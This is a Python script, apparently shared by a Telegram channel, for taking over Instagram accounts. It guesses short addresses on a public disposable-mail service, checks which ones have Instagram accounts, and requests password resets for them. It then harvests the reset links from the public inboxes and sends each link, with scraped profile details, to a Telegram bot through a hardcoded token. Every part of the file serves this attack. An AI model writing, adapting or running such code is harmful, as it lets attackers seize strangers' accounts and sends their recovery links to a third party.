#Telegram :@D1_R4
import os
import re
import html
import time
import uuid
import base64
import random
import string
import json
import requests
from threading import Thread, Lock
import webbrowser

try:
    import httpx
except ImportError:
    os.system("pip install httpx httpx[http2]")
    import httpx

try:
    from cfonts import render
except ImportError:
    os.system("pip install cfonts")
    from cfonts import render


b = random.randint(5, 208)
bo = f'\x1b[38;5;{b}m'
ED = '\x1b[38;5;208m'
YELLOW = '\033[1;33m'
F = '\033[2;32m'
M = '\033[2;36m'
Y = '\033[1;34m'
J = '\033[2;36m'
N = '\033[1;37m'

channel_link = "https://t.me/D1_R444"
webbrowser.open(channel_link)


ig_session = requests.Session()


def banner():
    render('{END}', colors=['red', 'white'], align='center')
    print(f'''{J}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 
 {N}DEV / @D1_R4{J}| {N} Ch:@D1_R444{J}| {N}PROGRAMMER /Naif
{J}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 
''')

banner()

token = "8880154979:AAHTej1MUFqUVCsH2c-cFAhhfZeasvlyRp4"
ID = "8502412097"

used_usernames = set()
lock = Lock()
hit = 0
badig = 0
badmil = 0
goodig = 0
bad_user = 0
dead = 0


def escape_html(s):
    if s is None:
        return "None"
    return (str(s)
            .replace("&", "&amp;")
            .replace("<", "&lt;")
            .replace(">", "&gt;"))


def get_user_id(username):
    try:
        headers = {
            'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36'
        }
        url = f"https://www.instagram.com/{username}/"
        response = requests.get(url, headers=headers, timeout=10)

        if response.status_code == 200:
            patterns = [
                r'"profilePage_(\d+)"',
                r'"id":"(\d+)"',
                r'"user_id":"(\d+)"',
                r'ownerId":"(\d+)"'
            ]
            for pattern in patterns:
                match = re.search(pattern, response.text)
                if match:
                    return match.group(1)
        return None
    except Exception:
        return None


def get_profile(user_id):
    try:
        data = {
            "lsd": ''.join(random.choices(string.ascii_letters + string.digits, k=32)),
            "variables": json.dumps({"id": int(user_id), "render_surface": "PROFILE"}),
            "doc_id": "7663723823674585"
        }
        response = ig_session.post(
            "https://www.instagram.com/api/graphql",
            headers={"X-FB-LSD": data["lsd"]},
            data=data,
            timeout=15,
        )
        result = response.json()
        user = result.get('data', {}).get('user', {})
        if not user:
            return None
        return {
            "username": user.get('username'),
            "id": user.get('pk'),
            "full_name": user.get('full_name'),
            "followers": user.get('follower_count', 0),
            "following": user.get('following_count', 0),
            "posts": user.get('media_count', 0),
            "is_private": "Yes" if user.get('is_private') else "No",
            "is_verified": "Yes" if user.get('is_verified') else "No",
        }
    except Exception:
        return None

#Telegram :@D1_R4
def info(user, username=None, rest_link=None):
    global hit
    with lock:
        hit += 1

    username_clean = username.split("@")[0] if username else None
    username_display = f"@{username_clean}" if username_clean else "None"
    profile_link = f"instagram.com/{username_clean}" if username_clean else "None"


    extra = None
    if username_clean:
        uid = get_user_id(username_clean)
        if uid:
            extra = get_profile(uid)

    if extra:
        full_name = extra["full_name"] or "None"
        followers = extra["followers"]
        following = extra["following"]
        posts = extra["posts"]
        is_private = extra["is_private"]
        is_verified = extra["is_verified"]
    else:
        full_name = "None"
        followers = "None"
        following = "None"
        posts = "None"
        is_private = "None"
        is_verified = "None"

    user_esc = escape_html(user)
    username_esc = escape_html(username_display)
    rest_esc = escape_html(rest_link) if rest_link else None
    profile_esc = escape_html(profile_link)
    name_esc = escape_html(full_name)
    followers_esc = escape_html(followers)
    following_esc = escape_html(following)
    posts_esc = escape_html(posts)
    private_esc = escape_html(is_private)
    verified_esc = escape_html(is_verified)


    msg_plain = f'''
New Hit 🎯
Name: {full_name}
Username: {username_display}
📧 {user}
👥 Followers: {followers}
👥 Following: {following}
🔒 Private: {is_private}
🔗 Reset Link: {rest_link}
🌐 {profile_link}
❝ By @D1_R4  ❞
'''

    rest_html = f'<a href="{rest_esc}">Reset Link</a>' if rest_esc else "None"

    msg_html = (
        "New Hit 🎯\n"
        f"Name: <code>{name_esc}</code>\n"
        f"Username: <code>{username_esc}</code>\n"
        f"📧 {user_esc} \n"
        f"👥 Followers: <code>{followers_esc}</code>\n"
        f"👥 Following: <code>{following_esc}</code>\n"
        f"🔒 Private: <code>{private_esc}</code>\n"
        f"🔗 {rest_html}\n"
        f"🌐 {profile_esc} \n"
        "❝ By @D1_R4  ❞"
    )

    try:
        with open('hits1.txt', 'a') as ff:
            ff.write(f'{msg_plain}\n')
    except:
        pass
#Telegram :@D1_R4
    try:
        requests.post(
            f"https://api.telegram.org/bot{token}/sendMessage",
            data={
                "chat_id": ID,
                "text": msg_html,
                "parse_mode": "HTML",
                "disable_web_page_preview": "true",
            },
            timeout=15,
        )
    except:
        pass


def wrest_reset_email(full_email):
    try:
        ig_did = str(uuid.uuid4()).upper()
        mid = base64.b64encode(uuid.uuid4().bytes).decode()[:32]
        headers = {
            "User-Agent": 'Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X) AppleWebKit/605.1.15',
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
            "x-ig-app-id": "567067343352427",
            "x-ig-device-id": ig_did,
            "x-ig-connection-type": "WIFI",
            "x-ig-capabilities": "3brTvw==",
            "x-ig-www-claim": "0",
            "x-requested-with": "XMLHttpRequest",
            "x-csrftoken": "missing",
            "Cookie": f"ig_did={ig_did}; mid={mid}; csrftoken=missing",
            "Origin": "https://www.instagram.com",
            "Referer": "https://instagram.com/accounts/password/reset/?source=fxcal",
        }
        resp = httpx.Client(http2=True, timeout=20).post(
            "https://www.instagram.com/api/v1/web/accounts/account_recovery_send_ajax/",
            data={"email_or_username": full_email},
            headers=headers,
        )
        body = (resp.text or "").lower()
        ok = resp.status_code == 200 and '"status":"fail"' not in body and '"status": "fail"' not in body
        
        return ok
    except Exception as e:
        pass
        return False


def wait_for_reset(email, max_wait=30, interval=3):
    h = {
        'accept': '*/*',
        'content-type': 'application/json',
        'origin': 'https://mailforspam.com',
        'referer': 'https://mailforspam.com/',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36',
    }

    deadline = time.time() + max_wait
    attempt = 0

    while time.time() < deadline:
        attempt += 1
        time.sleep(interval)

        try:
            r = requests.get(
                f'https://api.mailforspam.com/api/mailboxes/{email}/emails',
                params={'page': '1', 'page_size': '100', 'sort_by': 'date', 'sort_order': 'desc'},
                headers=h,
                timeout=15,
            ).json()
        except Exception as e:
            
            continue

        emails = r.get("emails") or []
        if not emails:
            
            continue

        di = emails[0]["id"]

        try:
            body = requests.get(
                f'https://api.mailforspam.com/api/mailboxes/{email}/emails/{di}',
                headers=h,
                timeout=15,
            ).json().get("body_html", "") or ""
        except Exception as e:
            
            continue

        m = re.search(r'https?://[^\s"\'<>]*accounts/password/reset/confirm/\?[^\s"\'<>]*', body)
        if m:
            rest_link = html.unescape(m.group(0))
            u = re.search(r'Hi\s+([A-Za-z0-9._]+)\s*,', body)
            username = u.group(1) if u else None
            
            return di, rest_link, username

        

    
    return None, None, None


def get_reset(email):
    if not wrest_reset_email(email):
        return None, None, None
    return wait_for_reset(email, max_wait=30, interval=3)


def rest(email):
    global bad_user, goodig, hit, badig, badmil, dead
    try:
        os.system('clear' if os.name == 'posix' else 'cls')
        tt = (f''' 
{YELLOW}*{YELLOW} {F}hits :{hit}      	    

{YELLOW}*{YELLOW} {ED}User: {email}  
	    
{YELLOW}*{YELLOW} {bo}Badig :{badig}

{YELLOW}*{YELLOW} {M}Dead :{dead}
	
{YELLOW}*{YELLOW} {Y}By: @D1_R4{Y}
	    ''')
        print(tt)

        url = "https://i.instagram.com/api/v1/users/check_email/"
        response = httpx.Client(http2=True).post(
            url,
            data=f"email={email}",
            headers={
                'User-Agent': "Instagram 166.0.0.30.120 Android (30/11; 1440dpi; 2560x1440; samsung; SM-G973F; x86_64; tablet; en_US; kirin)",
                'content-type': "application/x-www-form-urlencoded; charset=UTF-8"
            }
        )
        

        if 'email_is_taken' in response.text:
            di, rest_link, username = get_reset(email)
            if di:
                info(email, username, rest_link)
            else:
                with lock:
                    dead += 1
        else:
            with lock:
                badig += 1

    except Exception as e:
        print("Error:", e)


def users():
    while True:
        if random.random() < 0.5:
            charset = string.ascii_lowercase
        else:
            charset = string.ascii_lowercase + "0123456789"

        chosen_user = ''.join(random.choice(charset) for _ in range(random.choice([3, 4, 5])))

        with lock:
            if chosen_user in used_usernames:
                continue
            used_usernames.add(chosen_user)
#Telegram :@D1_R4
        email = chosen_user + "@mailforspam.com"
        rest(email)


for _ in range(10):
    Thread(target=users).start()
#Telegram :@D1_R4    